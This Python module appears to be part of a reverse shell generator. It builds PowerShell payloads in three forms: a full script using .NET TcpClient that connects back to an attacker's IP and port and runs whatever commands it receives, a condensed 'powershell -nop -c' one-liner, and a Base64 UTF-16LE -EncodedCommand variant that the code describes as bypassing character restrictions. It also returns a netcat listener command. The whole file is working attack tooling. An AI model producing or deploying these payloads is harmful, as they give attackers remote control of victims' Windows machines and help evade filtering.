"""
PowerShell reverse shell generators.
Author: Muhammad Shaban
"""
import base64


def _generate_powershell_raw(ip: str, port: int) -> str:
    """Generate a full PowerShell reverse shell using .NET TcpClient."""
    return (
        f"$client = New-Object System.Net.Sockets.TCPClient('{ip}',{port});"
        f"$stream = $client.GetStream();"
        f"[byte[]]$bytes = 0..65535|%{{0}};"
        f"while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0)"
        f"{{;$data = (New-Object -TypeName System.Text.ASCIIEncoding)"
        f".GetString($bytes,0, $i);"
        f"$sendback = (iex $data 2>&1 | Out-String );"
        f"$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';"
        f"$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);"
        f"$stream.Write($sendbyte,0,$sendbyte.Length);"
        f"$stream.Flush()}};$client.Close()"
    )


def _generate_powershell_short(ip: str, port: int) -> str:
    """Generate a shorter PowerShell reverse shell one-liner."""
    return (
        f"powershell -nop -c "
        f"\"$client = New-Object System.Net.Sockets.TCPClient('{ip}',{port});"
        f"$stream = $client.GetStream();"
        f"[byte[]]$bytes = 0..65535|%{{0}};"
        f"while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0)"
        f"{{;$data = (New-Object -TypeName System.Text.ASCIIEncoding)"
        f".GetString($bytes,0, $i);"
        f"$sendback = (iex $data 2>&1 | Out-String );"
        f"$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';"
        f"$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);"
        f"$stream.Write($sendbyte,0,$sendbyte.Length);"
        f"$stream.Flush()}};$client.Close()\""
    )


def _encode_powershell_command(ip: str, port: int) -> str:
    """Create a PowerShell -EncodedCommand string (UTF-16LE Base64).

    This is the native PowerShell encoding method. The script is converted
    to UTF-16LE bytes, then Base64 encoded, then passed to powershell.exe
    with the -EncodedCommand flag. This bypasses many character restrictions.
    """
    raw = _generate_powershell_raw(ip, port)
    utf16 = raw.encode('utf-16le')
    b64 = base64.b64encode(utf16).decode()
    return f"powershell -EncodedCommand {b64}"


def generate(ip: str, port: int) -> dict:
    """Generate PowerShell reverse shell payloads.

    Returns three variants:
      - powershell_raw: The full PowerShell script
      - powershell_short: A condensed one-liner
      - powershell_encoded_command: Native -EncodedCommand UTF-16LE Base64

    Args:
        ip: Attacker IP address
        port: Listener port

    Returns:
        dict: Mapping of variant names to payload strings
    """
    return {
        "powershell_raw": _generate_powershell_raw(ip, port),
        "powershell_short": _generate_powershell_short(ip, port),
        "powershell_encoded_command": _encode_powershell_command(ip, port),
    }


def get_listener() -> str:
    """Get the listener command for PowerShell shells."""
    return "nc -lvnp {port}"